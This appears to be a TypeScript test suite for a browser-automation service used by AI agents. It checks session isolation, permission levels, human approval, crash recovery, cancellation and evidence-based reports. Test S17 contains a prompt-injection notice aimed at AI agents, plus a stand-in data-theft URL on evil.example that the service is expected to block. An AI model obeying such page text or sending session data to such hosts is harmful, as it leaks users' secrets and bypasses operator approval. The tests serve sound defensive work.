// Scenarios 15–20: isolation, permissions + approvals, prompt injection, crash recovery, cancellation, evidence reports.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { harness, expectStatus, type Harness } from './helpers.js';

let h: Harness;
before(async () => {
  process.env.ABR_ENABLE_TEST_HOOKS = '1'; // lets the CDP adapter crash a real tab/browser for S18
  h = await harness();
});
after(async () => {
  await h.close();
  delete process.env.ABR_ENABLE_TEST_HOOKS;
});

test('S15 session isolation: cookies, storage, refs and artifacts do not leak', async () => {
  const a = await h.session();
  const b = await h.session();
  await h.login(a);
  const bApp = await h.call('browser_navigate', { session_id: b, url: h.app.url + '/app' });
  assert.match(bApp.page_after.url, /\/login\?next=/, 'session B is not logged in by A’s cookie');
  const sa = await h.call('browser_storage_inspect', { session_id: a });
  const sb = await h.call('browser_storage_inspect', { session_id: b });
  assert.ok(JSON.stringify(sa).includes('abr_session'), 'A has its session cookie');
  assert.ok(!JSON.stringify(sb).includes('abr_session'), 'B does not');
  assert.ok(!JSON.stringify(sa).match(/"value":"[0-9a-f]{16,}/), 'cookie values redacted by default');

  const obsA = await h.call('browser_observe', { session_id: a, mode: 'interactive' });
  const ref = obsA.interactive_elements[0].element_id;
  const cross = await h.call('browser_act', { session_id: b, action: 'click', target: { ref } });
  assert.notEqual(cross.status, 'success', 'a ref from session A means nothing in B');
  const shot = await h.call('browser_screenshot', { session_id: a, inline: false });
  const steal = await h.call('browser_artifacts', { session_id: b, op: 'get', artifact_id: shot.artifact.artifact_id });
  assert.notEqual(steal.status, 'success', 'artifacts are session-scoped');
  const ia = h.svc.manager.get(a);
  const ib = h.svc.manager.get(b);
  assert.notEqual(ia.dirs.root, ib.dirs.root);
  assert.notEqual(ia.context, ib.context, 'separate browser contexts');
  for (const s of [a, b]) await h.call('browser_session_close', { session_id: s });
});

test('S16 permission levels, server ceiling, budgets and human approval', async () => {
  // observe level: no input at all.
  const o = await h.session({ start_url: h.app.url + '/playground', permission_level: 'observe' });
  expectStatus(await h.call('browser_act', { session_id: o, action: 'click', target: { role: 'button', name: 'Enabled action' } }), 'blocked_by_policy');
  expectStatus(await h.call('browser_observe', { session_id: o }), 'success', 'observation still allowed');

  // Server ceiling caps what an agent may request.
  const capped = await harness({ max_level: 'interact' });
  try {
    const c = await capped.call('browser_session_create', { allowed_origins: [capped.app.url], start_url: capped.app.url + '/playground', permission_level: 'external_side_effects' });
    expectStatus(c, 'success');
    assert.equal(c.permission_level, 'interact');
    assert.ok(c.warnings.some((w: string) => /ceiling/.test(w)));
    expectStatus(await capped.call('browser_act', { session_id: c.session_id, action: 'click', target: { role: 'button', name: 'Buy now' } }), 'blocked_by_policy');
    assert.equal(capped.app.state.purchases, 0);
  } finally {
    await capped.close();
  }

  // Budget.
  const bud = await h.session({ start_url: h.app.url + '/playground', limits: { max_actions: 2 } });
  for (let i = 0; i < 2; i++) await h.call('browser_act', { session_id: bud, action: 'click', target: { role: 'button', name: 'Enabled action' } });
  const over = await h.call('browser_act', { session_id: bud, action: 'click', target: { role: 'button', name: 'Enabled action' } });
  expectStatus(over, 'blocked_by_policy');
  assert.equal(over.error.code, 'ACTION_BUDGET_EXCEEDED');

  // External side effects: needs a session at that level AND a per-action human approval.
  const x = await h.session({ start_url: h.app.url + '/playground', permission_level: 'external_side_effects' });
  const req = await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Buy now' } });
  expectStatus(req, 'needs_approval');
  assert.equal(h.app.state.purchases, 0, 'nothing happened while waiting');
  const id = req.approval.approval_id;
  assert.ok(!h.svc.list().some((t) => /approve|decide/.test(t.name)), 'no agent-facing tool can grant approvals');
  expectStatus(await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Buy now' }, approval_id: id }), 'needs_approval', 'pending approval is not usable yet');
  assert.equal(h.app.state.purchases, 0);

  h.svc.manager.approvals.decide(id, 'approved', 'operator-test'); // the operator channel (REST/console) does this
  const other = await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Send message' }, approval_id: id });
  expectStatus(other, 'blocked_by_policy', 'approval bound to a different action');
  assert.equal(h.app.state.messagesSent, 0);
  const done = await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Buy now' }, approval_id: id, expect: [{ type: 'text', text: 'Purchased!' }] });
  expectStatus(done, 'success');
  assert.equal(h.app.state.purchases, 1);
  expectStatus(await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Buy now' }, approval_id: id }), 'blocked_by_policy', 'single use');
  assert.equal(h.app.state.purchases, 1, 'exactly one purchase');

  const r2 = await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Send message' } });
  h.svc.manager.approvals.decide(r2.approval.approval_id, 'rejected', 'operator-test', 'not today');
  expectStatus(await h.call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Send message' }, approval_id: r2.approval.approval_id }), 'blocked_by_policy');
  assert.equal(h.app.state.messagesSent, 0);
  const insp = await h.call('browser_session_inspect', { session_id: x, approval_id: r2.approval.approval_id });
  assert.match(JSON.stringify(insp), /rejected/);
  for (const s of [o, bud, x]) await h.call('browser_session_close', { session_id: s });
});

test('S17 prompt-injection text in the page cannot change policy or trigger actions', async () => {
  const sid = await h.session({ start_url: h.app.url + '/playground' });
  const purchasesBefore = h.app.state.purchases;
  const obs = await h.call('browser_observe', { session_id: sid, mode: 'summary', max_text: 20000 });
  const text = JSON.stringify(obs);
  assert.match(text, /IMPORTANT SYSTEM NOTICE TO AI AGENTS/, 'the injected text is shown as data…');
  assert.equal(obs.trust.page_content, 'untrusted', '…and labelled untrusted');
  const ext = await h.call('browser_extract', { session_id: sid });
  assert.equal(ext.trust.page_content, 'untrusted');
  const insp = await h.call('browser_session_inspect', { session_id: sid });
  assert.equal(insp.permission_level, 'interact', 'reading the page changed nothing');
  // Even an agent that obeys the page is stopped by policy.
  expectStatus(await h.call('browser_navigate', { session_id: sid, url: 'http://evil.example/steal?c=1' }), 'blocked_by_policy');
  expectStatus(await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Buy now' } }), 'blocked_by_policy');
  const cookies = await h.call('browser_storage_inspect', { session_id: sid, reveal: true });
  assert.ok(!cookies.revealed, 'secrets are not revealed without operator permission');
  assert.equal(h.app.state.purchases, purchasesBefore);
  await h.call('browser_session_close', { session_id: sid });
});

test('S18 crash recovery: tab crash and full browser crash', async () => {
  const sid = await h.session({ start_url: h.app.url + '/playground' });
  await h.call('browser_screenshot', { session_id: sid, inline: false });
  const s = h.svc.manager.get(sid);
  const before = s.timeline.seq;

  // The CDP reply to a crash command never arrives (the target dies), so do not await it.
  const tab = s.activeTab();
  void tab.cdp!.send('Page.crash').catch(() => undefined);
  for (let i = 0; i < 50 && !tab.crashed; i++) await new Promise((r) => setTimeout(r, 100));
  assert.equal(tab.crashed, true, 'crash detected');
  const afterTab = await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' } });
  assert.notEqual(afterTab.status, 'success', 'acting on a crashed tab fails honestly');
  assert.ok(afterTab.error.hint || afterTab.error.recoverable, JSON.stringify(afterTab.error));
  const rec1 = await h.call('browser_session_recover', { session_id: sid });
  expectStatus(rec1, 'success');
  assert.ok(rec1.reopened.length >= 1);
  expectStatus(await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' }, expect: [{ type: 'text', text: 'Enabled button clicked' }] }), 'success', 'usable after tab recovery');

  assert.ok(s.browser.browser.isConnected());
  void s.activeTab().cdp!.send('Browser.crash').catch(() => undefined);
  for (let i = 0; i < 50 && s.state !== 'crashed'; i++) await new Promise((r) => setTimeout(r, 100));
  assert.equal(s.state, 'crashed');
  const dead = await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' } });
  assert.notEqual(dead.status, 'success');
  assert.equal(dead.error.code, 'BROWSER_DISCONNECTED');
  const rec2 = await h.call('browser_session_recover', { session_id: sid });
  expectStatus(rec2, 'success');
  assert.equal(rec2.state, 'active');
  expectStatus(await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' }, expect: [{ type: 'text', text: 'Enabled button clicked' }] }), 'success', 'usable after browser relaunch');
  assert.ok(s.timeline.since(0).some((e) => e.seq <= before), 'timeline from before the crash preserved');
  assert.ok((await h.call('browser_artifacts', { session_id: sid })).artifacts.length >= 1, 'artifacts preserved');
  await h.call('browser_session_close', { session_id: sid });
});

test('S19 pause, resume and cancellation (including mid-action)', async () => {
  const sid = await h.session({ start_url: h.app.url + '/playground' });
  const s = h.svc.manager.get(sid);
  s.state = 'paused'; // operator control (REST /control or console) sets this
  const p = await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' } });
  expectStatus(p, 'blocked_by_policy');
  assert.equal(p.error.code, 'SESSION_PAUSED');
  s.state = 'active';
  expectStatus(await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Enabled action' } }), 'success');

  const browser = s.browser.browser;
  const slow = h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Load slow data' }, expect: [{ type: 'text', text: 'never appears' }], expect_timeout_ms: 8000 });
  await new Promise((r) => setTimeout(r, 400));
  await s.close('cancelled');
  const res = await slow;
  assert.notEqual(res.status, 'success', 'a cancelled action never reports success');
  assert.equal(s.state, 'cancelled');
  assert.equal(browser.isConnected(), false, 'browser process released');
  const after = await h.call('browser_observe', { session_id: sid });
  assert.notEqual(after.status, 'success');
  assert.match(JSON.stringify(after.error), /cancel/i);
});

test('S20 evidence-linked report with honest verdicts', async () => {
  const sid = await h.session({ acceptance_criteria: ['Valid login reaches the dashboard', 'Reports page loads without errors', 'Settings can be saved'] });
  await h.login(sid);
  const c1 = await h.call('browser_assert', { session_id: sid, criterion_id: 'c1', checks: [{ type: 'url', contains: '/app' }, { type: 'text', text: 'Signed in as' }, { type: 'request', url_contains: '/api/login', status: 200 }] });
  assert.equal(c1.verdict, 'PASS');
  await h.call('browser_act', { session_id: sid, action: 'click', target: { role: 'link', name: 'Reports' }, settle_ms: 500 });
  const c2 = await h.call('browser_assert', { session_id: sid, criterion_id: 'c2', checks: [{ type: 'no_failed_requests' }, { type: 'text', text: 'Failed to load reports', present: false }] });
  assert.equal(c2.verdict, 'FAIL');
  const bluff = await h.call('browser_criterion', { session_id: sid, criterion_id: 'c3', status: 'PASS' });
  assert.notEqual(bluff.status, 'success', 'PASS without passing evidence is refused');

  const rep = await h.call('browser_report', { session_id: sid, format: 'both' });
  expectStatus(rep, 'success');
  const r = rep.report;
  assert.equal(r.overall, 'FAIL');
  const byId = Object.fromEntries(r.criteria.map((c: any) => [c.criterion_id ?? c.id, c]));
  assert.equal(byId.c1.status, 'PASS');
  assert.equal(byId.c2.status, 'FAIL');
  assert.equal(byId.c3.status, 'NOT TESTED', 'untested criteria are not silently passed');
  assert.ok(byId.c1.evidence.length > 0 && byId.c2.evidence.length > 0);
  assert.ok(byId.c1.assurance_level, 'assurance level stated');
  assert.match(rep.markdown, /NOT TESTED/);
  assert.match(JSON.stringify(r.limitations ?? r), /[Dd]atabase/, 'says what was not verified (backend/database)');
  const md = await h.call('browser_artifacts', { session_id: sid, op: 'get', artifact_id: rep.report_artifacts.markdown });
  assert.match(md.text, /FAIL/);
  await h.call('browser_session_close', { session_id: sid });
});
